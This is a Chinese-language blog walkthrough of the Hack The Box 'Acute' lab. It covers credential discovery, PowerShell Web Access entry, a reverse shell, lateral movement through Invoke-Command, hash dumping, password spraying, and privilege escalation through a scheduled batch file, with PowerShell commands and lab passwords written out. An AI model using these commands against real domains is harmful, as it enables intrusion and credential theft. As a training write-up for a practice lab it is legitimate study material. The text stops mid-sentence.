---
title: "HTB · Acute"
published: 2024-10-11T14:39:00.000+00:00
description: "端口扫描没发现东西： 打开网站看一下： 修改hosts: 然后这里是我看到了，但是不知道怎么利用的： 这里的用户名是看到了： 同时，这个word也看到了： 但是没看文件属性： 然后是文件内容，英语挺重要： 原始密码是：Password1! "
category: "HTB"
tags: ["Windows", "Web漏洞", "Bypass"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 获取立足点

端口扫描没发现东西：

![](./img-04.webp)

打开网站看一下：

![](./img-05.webp)

修改hosts:

![](./img-06.webp)

然后这里是我看到了，但是不知道怎么利用的：

这里的用户名是看到了：

![](./img-07.webp)

同时，这个word也看到了：

![](./img-08.webp)

但是没看文件属性：

![](./img-09.webp)

然后是文件内容，英语挺重要：

原始密码是：Password1!

![](./img-10.webp)

然后这里其实涉及了一个知识盲区，PSWA是什么东西：

![](./img-11.webp)

![](./img-12.webp)

然后上面说到的会议连接在这里：

![](./img-13.webp)

打开页面：

[https://atsserver.acute.local/Acute_Staff_Access](https://atsserver.acute.local/Acute_Staff_Access)

![](./img-14.webp)

然后这里Computer name应该是Acute-PC01，是word里面的作者，密码是Password1!，账户是网页上的，但是经过尝试，均为失败：

然后问了一下GPT：

![](./img-15.webp)

也就是说可能是这种变形：

![](./img-16.webp)

账户名是：EDavies

![](./img-17.webp)

反弹shell:

这里看是下载成功了，但是好像有杀软，被杀了：

![](./img-18.webp)

然后是我没想到的，我认为应该是进行免杀，但是作者是给了免杀目录的，我不太明白这是否具备普适性，所以我问了一下GPT：

![](./img-19.webp)

所以还是英语不太好，吃大亏了：

![](./img-20.webp)

使用Get-ChildItem -Force可以查看隐藏文件

![](./img-21.webp)

## 权限提升

好吧，这里还是没办法，参考官方文档，只能使用msf了：

把进程迁移到了explorer:

![](./img-22.webp)

通过qwinsta /server:127.0.0.1命令，可以看到edavies用户，也就是当前用户，使用了远程：

![](./img-23.webp)

使用

![](./img-24.webp)

![](./img-25.webp)

那么这里可以看到几个信息，主机名：atsserver，密码：w3_4R3_th3_f0rce，用户名：acute\imonks:

使用账号密码申请凭据，执行命令：

```
$passwd = ConvertTo-SecureString "W3_4R3_th3_f0rce." -AsPlainText -force
$cred = New-Object System.Management.Automation.PSCredential ("acute\imonks", $passwd)
Invoke-Command -computername ATSSERVER -ConfigurationName dc_manage -ScriptBlock {whoami} -credential $cred
```

![](./img-26.webp)

此时应该是在另外一台主机了，重新侦察信息：

![](./img-27.webp)

拿到第一个flag和第二个凭据：

$securepasswd = '01000000d08c9ddf0115d1118c7a00c04fc297eb0100000096ed5ae76bd0da4c825bdd9f24083e5c0000000002000000000003660000c00000001000000080f704e251793f5d4f903c7158c8213d0000000004800000a000000010000000ac2606ccfda6b4e0a9d56a20417d2f67280000009497141b794c6cb963d2460bd96ddcea35b25ff248a53af0924572cd3ee91a28dba01e062ef1c026140000000f66f5cec1b264411d8a263a2ca854bc6e453c51'

$passwd = $securepasswd | ConvertTo-SecureString

$creds = New-Object System.Management.Automation.PSCredential ("acute\jmorgan", $passwd)

Invoke-Command -ScriptBlock {Get-Volume} -ComputerName Acute-PC01 -Credential $creds

这个用户叫做jmorgan，主机名是 Acute-PC01，也就是我们当前的这台主机，看看这个用户的权限：

可以发现是这台机器的管理员用户，也就是说我们可以尝试获取到本台主机的管理员权限，

![](./img-28.webp)

这时候想到的就是，反弹一个shell回来：

修改原来的代码为：

```
Invoke-Command -computername ATSSERVER -ConfigurationName dc_manage -ScriptBlock {((Get-Content "c:\users\imonks\Desktop\wm.ps1" -Raw) -replace 'Get-Volume','cmd.exe /c c:\utils\cxk2.exe') | set-content -path c:\users\imonks\Desktop\wm.ps1} -credential $cred
```

查看修改效果：

![](./img-29.webp)

执行一下这个代码：

```
Invoke-Command -computername ATSSERVER -ConfigurationName dc_manage -ScriptBlock {c:\users\imonks\Desktop\wm.ps1} -credential $cred
```

![](./img-30.webp)

当前用户：

![](./img-31.webp)

当前IP：

![](./img-32.webp)

hashdump:

![](./img-33.webp)

administrator 是Password@123，两个为空：

![](./img-34.webp)

这个密码，是这台机器的，别忘了还有一台叫做ATSSERVER的机器：

这台机器有以下账户：

![](./img-35.webp)

尝试使用Password@123进行登录：

使用awallace登录成功：

![](./img-36.webp)

然后在C:\Program Files目录中，找到一个目录，叫做keepmeon，这个目录使用imonks用户是进不去的，只能使用awallace用户登录：

![](./img-37.webp)

![](./img-38.webp)

查看：

![](./img-39.webp)

这个就比较简单了，计划任务提权：

![](./img-40.webp)

但是这里说了，只有lois使用，这个lois是什么权限，我们就能提升到什么权限：

![](./img-41.webp)

路易斯是网站管理员，看看site_admin

![](./img-42.webp)

根据描述，这个组可以访问domain group:

![](./img-43.webp)

本来想重新弹个shell回来，但是琢磨着，可能有杀软，就还是改一下管理组吧：

```
Invoke-Command -ComputerName ATSSERVER -ConfigurationName dc_manage -Credential $cred -ScriptBlock {Set-Content -Path 'c:\program files\Keepmeon\admin.bat' -Value 'net group site_admin awallace /add /domain'}
```

![](./img-44.webp)

![](./img-45.webp)

再次查看就可以看到awallace在组内了：

![](./img-46.webp)

然后就可以进去administrator目录了：

![](./img-47.webp)

查看：

![](./img-48.webp)

## 总结

这个实验室巨难，是一个域内的靶场，两台主机，来回反复获取凭证。

梳理一下流程：

##### 入口IP：10.10.11.145 

##### 端口扫描：

发现443 https端口，浏览器访问失效，通过证书发现域名，修改hosts文件，成功访问到了网页。

##### web渗透：

首页about us，泄露部分出名员工名称，同时有个新人表单，通过新人表单，可以发现PSWA入口以及默认密码：Password1!，以及创建者主机信息：Acute-PC01以及

##### 后渗透阶段：

这台靶机目前最好还是使用

##### 后渗透-横向移动阶段1：

通过查看当前的远程登录会话，可以发现目前的用户acute\edavies是使用了RDP的，使用meterpreter的屏幕监控功能，查看当前用户的操作，发现了另外一台主机名为：ATSSERVER，以及一个相关凭证：密码：W3_4R3_th3_f0rce.用户：acute\imonks，使用powershell，申请凭证，获取到ATSSERVER普通权限，可以拿到第一个user.txt，同时使用这个用户可以发现Program Files目录下有个keepmeon目录，是用户安装的，非常规软件目录，但是当前\imonks用户没有权限进入。

##### **后渗透-横向移动阶段2：**

在第一个user.txt的附近有主机Acute-PC01的脚本信息，虽然密码进行了加密，但是可以修改脚本达到命令执行的效果，反弹一个脚本内用户的权限为：acute\jmorgan，属于本地管理员用户组，也就是说我们拿到了Acute-PC01主机的管理员权限。

##### **后渗透-横向移动阶段3：**

使用Acute-PC01主机的管理员权限dumphash，拿到本地administrator的密码，但是无法登录ATSSERVER，由于我们之前拥有ATSSERVER的imonks用户，通过查看用户目录，可以知道该主机有哪些用户登录过了，使用Acute-PC01主机的密码进行喷洒，成功获取了一个名为awallace的用户。

##### **后渗透-横向移动阶段4：**

awallace用户可以进去keepmeon目录，这个目录下面有个bat文件，内容为计划任务，执行者为